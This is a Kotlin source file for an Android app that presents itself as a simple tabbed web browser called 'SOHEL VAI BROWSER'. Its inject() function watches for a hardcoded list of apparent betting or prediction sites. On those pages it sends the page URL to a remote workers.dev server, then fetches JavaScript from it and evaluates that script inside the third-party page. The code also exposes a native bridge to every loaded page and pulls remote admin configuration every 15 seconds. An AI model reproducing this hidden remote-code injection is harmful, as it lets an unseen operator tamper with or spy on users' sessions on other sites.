package com.sohelvaibrowser

import android.app.*
import android.graphics.Bitmap
import android.graphics.Color
import android.os.*
import android.view.*
import android.view.inputmethod.EditorInfo
import android.webkit.*
import android.widget.*
import java.net.HttpURLConnection
import java.net.URI
import java.net.URL
import java.net.URLEncoder
import java.util.concurrent.Executors
import org.json.JSONObject

class MainActivity : Activity() {
    companion object {
        private const val API = "https://sohel-vai-unified-api.mk5188308.workers.dev"
        private const val PREF = "svbrowser"
        private const val BG = 0xFF292D2F.toInt()
        private const val SUR = 0xFF34393B.toInt()
    }

    private val io = Executors.newSingleThreadExecutor()
    private val tabs = mutableListOf<WebView>()
    private var tab = 0
    private var incognito = false
    private var cfg = JSONObject()

    private lateinit var root: LinearLayout
    private lateinit var url: EditText
    private lateinit var holder: FrameLayout
    private lateinit var badge: TextView

    private val h = Handler(Looper.getMainLooper())
    private val poll = object : Runnable {
        override fun run() {
            loadConfig()
            h.postDelayed(this, 15000)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        shell()
        newTab()
        loadConfig()
        h.postDelayed(poll, 15000)
    }

    private fun shell() {
        root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(BG)
        }

        val top = LinearLayout(this).apply {
            gravity = Gravity.CENTER_VERTICAL
            setPadding(9, 8, 9, 8)
            setBackgroundColor(BG)
        }

        top.addView(label("◉", 24f) { home() }, LinearLayout.LayoutParams(40, 48))
        url = EditText(this).apply {
            hint = "Search Google or type URL"
            setSingleLine()
            textSize = 16f
            setTextColor(-1)
            setHintTextColor(0xFFD5D5D5.toInt())
            setPadding(16, 0, 10, 0)
            setBackgroundColor(0xFF62676B.toInt())
            imeOptions = EditorInfo.IME_ACTION_GO
            setOnEditorActionListener { _, a, _ ->
                if (a == EditorInfo.IME_ACTION_GO || a == EditorInfo.IME_ACTION_DONE) {
                    go(text.toString())
                    true
                } else {
                    false
                }
            }
        }
        top.addView(url, LinearLayout.LayoutParams(0, 46, 1f))
        top.addView(label("⋮", 24f) { menu() }, LinearLayout.LayoutParams(42, 46))
        root.addView(top)

        holder = FrameLayout(this)
        root.addView(holder, LinearLayout.LayoutParams(-1, 0, 1f))

        val nav = LinearLayout(this).apply {
            gravity = Gravity.CENTER
            setBackgroundColor(BG)
        }
        nav.addView(label("‹", 28f) { back() }, weight())
        nav.addView(label("›", 28f) { active()?.let { if (it.canGoForward()) it.goForward() } }, weight())
        nav.addView(label("＋", 26f) { newTab() }, weight())
        badge = label("1", 17f) { tabsDialog() }
        nav.addView(badge, weight())
        nav.addView(label("↻", 23f) { active()?.reload() }, weight())
        root.addView(nav)

        setContentView(root)
    }

    private fun weight() = LinearLayout.LayoutParams(0, 50, 1f)

    private fun label(s: String, size: Float, fn: () -> Unit) = TextView(this).apply {
        text = s
        textSize = size
        gravity = Gravity.CENTER
        setTextColor(Color.WHITE)
        setOnClickListener { fn() }
    }

    private fun active() = tabs.getOrNull(tab)

    private fun back() {
        val w = active()
        if (w?.canGoBack() == true) {
            w.goBack()
        } else {
            home()
        }
    }

    private fun newTab() {
        val w = WebView(this)
        w.settings.javaScriptEnabled = true
        w.settings.domStorageEnabled = true
        w.settings.databaseEnabled = true
        w.settings.loadsImagesAutomatically = true
        w.settings.useWideViewPort = true
        w.settings.loadWithOverviewMode = true
        w.settings.mixedContentMode = WebSettings.MIXED_CONTENT_NEVER_ALLOW
        w.settings.allowFileAccess = false
        w.settings.allowContentAccess = false
        w.addJavascriptInterface(Bridge(), "SVBrowser")
        w.webViewClient = object : WebViewClient() {
            override fun onPageStarted(v: WebView?, u: String?, f: Bitmap?) {
                if (v === active() && !u.isNullOrBlank()) url.setText(u)
            }

            override fun onPageFinished(v: WebView?, u: String?) {
                if (v == null || v !== active() || u.isNullOrBlank()) return
                url.setText(u)
                if (!incognito) saveHistory(u)
                inject(v, u)
            }

            override fun shouldOverrideUrlLoading(v: WebView?, r: WebResourceRequest?): Boolean {
                val s = r?.url?.scheme
                return s != "http" && s != "https"
            }
        }
        w.webChromeClient = WebChromeClient()
        tabs.add(w)
        holder.addView(w, FrameLayout.LayoutParams(-1, -1))
        tab = tabs.lastIndex
        tabs.forEachIndexed { i, x -> x.visibility = if (i == tab) View.VISIBLE else View.GONE }
        badge.text = tabs.size.toString()
        home()
    }

    private fun go(v: String) {
        var x = v.trim()
        if (x.isEmpty()) return
        if (!x.contains("://")) {
            x = if (x.contains(".") && !x.contains(" ")) {
                "https://$x"
            } else {
                "https://www.google.com/search?q=" + URLEncoder.encode(x, "UTF-8")
            }
        }
        active()?.loadUrl(x)
    }

    private fun home() {
        val title = esc(cfg.optString("browserTitle", cfg.optString("panelName", "SOHEL VAI BROWSER")))
        val logo = cfg.optString("browserLogoUrl", cfg.optString("emblemUrl", ""))
        val accent = cfg.optString("accentColor", "#e94e9a")
        val html = """<!doctype html><html><head><meta name=viewport content="width=device-width,initial-scale=1"><style>*{box-sizing:border-box}body{margin:0;background:#292d2f;color:#fff;font-family:Arial;padding:22px 16px}.status{color:#aaa;margin:4px 5px 65px}.brand{text-align:center;font-size:27px;font-weight:bold;color:$accent;margin-bottom:48px}.brand img{width:58px;height:58px;display:block;margin:0 auto 10px}.search{display:flex;gap:10px;background:#62676b;border-radius:40px;padding:17px}.search input{width:100%;background:transparent;border:0;outline:0;color:white;font-size:17px}.pills{display:flex;gap:10px;margin:12px 0 24px}.pill{flex:1;background:#62666e;border-radius:30px;text-align:center;padding:15px}.tiles{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;background:#34393b;border-radius:22px;padding:18px 8px}.tile{text-align:center;color:#ddd;font-size:13px;overflow-wrap:anywhere}.ico{width:58px;height:58px;border-radius:50%;background:#454b50;display:grid;place-items:center;margin:0 auto 10px;font-size:21px}.section{margin-top:20px;background:#34393b;border-radius:22px;padding:20px}.grid{display:grid;grid-template-columns:repeat(4,1fr);text-align:center;color:#bbb;font-size:13px}.grid div{padding:15px 2px}.sym{font-size:27px;color:#9bc8ff;display:block;margin-bottom:10px}</style></head><body><div class=status>● SOHEL VAI BROWSER</div><div class=brand>${if (logo.isNotBlank()) "<img src='${esc(logo)}'>" else ""}$title</div><div class=search><span>🌐</span><input id=q placeholder="Search Google or type URL" onkeydown="if(event.key==='Enter')search()"><span onclick=search()>⌕</span></div><div class=pills><div class=pill onclick=search()>✦ AI Mode</div><div class=pill onclick="SVBrowser.incognito()">♧ Incognito</div></div><div class=tiles><div class=tile onclick="SVBrowser.open('https://google.com')"><div class=ico>G</div>Google</div><div class=tile onclick="SVBrowser.open('https://www.nytimes.com/games/wordle/index.html')"><div class=ico>▦</div>Wordle</div><div class=tile onclick="SVBrowser.open('https://amazon.com')"><div class=ico>a</div>Amazon</div><div class=tile onclick="SVBrowser.open('https://facebook.com')"><div class=ico>f</div>Facebook</div></div><div class=section><b>Shortcuts</b><div class=grid><div onclick="SVBrowser.menu('bookmarks')"><span class=sym>☆</span>Bookmarks</div><div onclick="SVBrowser.menu('reading')"><span class=sym>▤</span>Reading list</div><div onclick="SVBrowser.menu('tabs')"><span class=sym>▣</span>Recent tabs</div><div onclick="SVBrowser.menu('history')"><span class=sym>◷</span>History</div></div></div><div class=section><b>Discover</b><p style=color:#aaa>Browse the web with SOHEL VAI.</p></div><script>function search(){let q=document.getElementById('q').value;if(q)SVBrowser.open(q)}</script></body></html>"""
        active()?.loadDataWithBaseURL("https://sohelvai.home/", html, "text/html", "UTF-8", null)
        url.setText("")
    }

    inner class Bridge {
        @JavascriptInterface
        fun open(s: String) {
            runOnUiThread { go(s) }
        }

        @JavascriptInterface
        fun menu(s: String) {
            runOnUiThread {
                when (s) {
                    "tabs" -> tabsDialog()
                    "history" -> saved("history")
                    "bookmarks" -> saved("bookmarks")
                }
            }
        }

        @JavascriptInterface
        fun incognito() {
            runOnUiThread {
                incognito = true
                active()?.clearHistory()
                active()?.clearCache(true)
                Toast.makeText(
                    this@MainActivity,
                    "Incognito-style local history suppression enabled",
                    Toast.LENGTH_SHORT
                ).show()
            }
        }
    }

    private fun inject(view: WebView, page: String) {
        val host = try {
            URI(page).host?.lowercase()
        } catch (_: Exception) {
            null
        } ?: return
        val allowed = setOf("dkwin9.com", "18bdwin24.com", "bdwin24.one", "www.hgzy36.com")
        if (host !in allowed) return
        io.execute {
            try {
                val c = URL("$API/v1/panel/bootstrap").openConnection() as HttpURLConnection
                c.requestMethod = "POST"
                c.connectTimeout = 8000
                c.readTimeout = 15000
                c.doOutput = true
                c.setRequestProperty("Content-Type", "application/json")
                val body = JSONObject().put("host", host).put("pageUrl", page).toString()
                c.outputStream.use { it.write(body.toByteArray()) }
                if (c.responseCode !in 200..299) return@execute
                val obj = JSONObject(c.inputStream.bufferedReader().use { it.readText() })
                val js = obj.optString("bootstrapJs", "")
                if (obj.optBoolean("allowed") && js.isNotBlank()) {
                    runOnUiThread {
                        if (view === active() && view.url == page) {
                            view.evaluateJavascript(
                                "(function(){try{(0,eval)(${JSONObject.quote(js)})}catch(e){console.error(e)}})()",
                                null
                            )
                        }
                    }
                }
            } catch (_: Exception) {
            }
        }
    }

    private fun loadConfig() {
        io.execute {
            try {
                val c = URL("$API/api/admin/panel-config").openConnection() as HttpURLConnection
                c.connectTimeout = 7000
                c.readTimeout = 7000
                c.setRequestProperty("Cache-Control", "no-cache")
                val o = JSONObject(c.inputStream.bufferedReader().use { it.readText() })
                if (o.optBoolean("success") || o.optBoolean("ok")) {
                    val next = o.optJSONObject("config") ?: JSONObject()
                    runOnUiThread {
                        cfg = next
                        if (active()?.url?.startsWith("https://sohelvai.home") == true) home()
                    }
                }
            } catch (_: Exception) {
            }
        }
    }

    private fun menu() {
        AlertDialog.Builder(this)
            .setTitle("SOHEL VAI BROWSER")
            .setItems(
                arrayOf(
                    "Home",
                    "New Tab",
                    "Tabs",
                    "Bookmark This Page",
                    "Bookmarks",
                    "History",
                    "Incognito",
                    "Refresh Remote Config",
                    "Settings"
                )
            ) { _, i ->
                when (i) {
                    0 -> home()
                    1 -> newTab()
                    2 -> tabsDialog()
                    3 -> bookmark()
                    4 -> saved("bookmarks")
                    5 -> saved("history")
                    6 -> {
                        incognito = true
                        active()?.clearHistory()
                    }
                    7 -> loadConfig()
                    8 -> AlertDialog.Builder(this)
                        .setMessage("Remote settings sync every 15 seconds. Admin changes are applied on refresh or next page load.")
                        .setPositiveButton("Refresh", null)
                        .show()
                }
            }.show()
    }

    private fun tabsDialog() {
        val labels = tabs.mapIndexed { i, w ->
            "${if (i == tab) "● " else ""}Tab ${i + 1} — ${w.title ?: "New Tab"}"
        }.toTypedArray()
        AlertDialog.Builder(this)
            .setTitle("Tabs")
            .setItems(labels) { _, i ->
                tab = i
                tabs.forEachIndexed { n, w -> w.visibility = if (n == tab) View.VISIBLE else View.GONE }
                url.setText(active()?.url ?: "")
            }
            .setNeutralButton("New Tab") { _, _ -> newTab() }
            .setNegativeButton("Close Current") { _, _ -> closeTab() }
            .show()
    }

    private fun closeTab() {
        if (tabs.size <= 1) {
            home()
            return
        }
        val w = tabs.removeAt(tab)
        holder.removeView(w)
        w.destroy()
        tab = (tab - 1).coerceAtLeast(0)
        tabs.forEachIndexed { i, v -> v.visibility = if (i == tab) View.VISIBLE else View.GONE }
        badge.text = tabs.size.toString()
    }

    private fun bookmark() {
        val u = active()?.url ?: return
        val p = getSharedPreferences(PREF, 0)
        p.edit().putString("bookmarks", u + "\n" + (p.getString("bookmarks", "") ?: "")).apply()
        Toast.makeText(this, "Bookmark saved", Toast.LENGTH_SHORT).show()
    }

    private fun saveHistory(u: String) {
        if (incognito) return
        val p = getSharedPreferences(PREF, 0)
        p.edit().putString("history", (u + "\n" + (p.getString("history", "") ?: "")).take(20000)).apply()
    }

    private fun saved(key: String) {
        val lines = (getSharedPreferences(PREF, 0).getString(key, "") ?: "")
            .lines()
            .filter { it.isNotBlank() }
            .distinct()
            .take(80)
        AlertDialog.Builder(this)
            .setTitle(key)
            .setItems(lines.toTypedArray()) { _, i -> go(lines[i]) }
            .setPositiveButton("Close", null)
            .show()
    }

    private fun esc(s: String) = s
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace("'", "&#39;")
        .replace("\"", "&quot;")

    override fun onBackPressed() {
        back()
    }

    override fun onDestroy() {
        h.removeCallbacks(poll)
        tabs.forEach { it.destroy() }
        io.shutdownNow()
        super.onDestroy()
    }
}
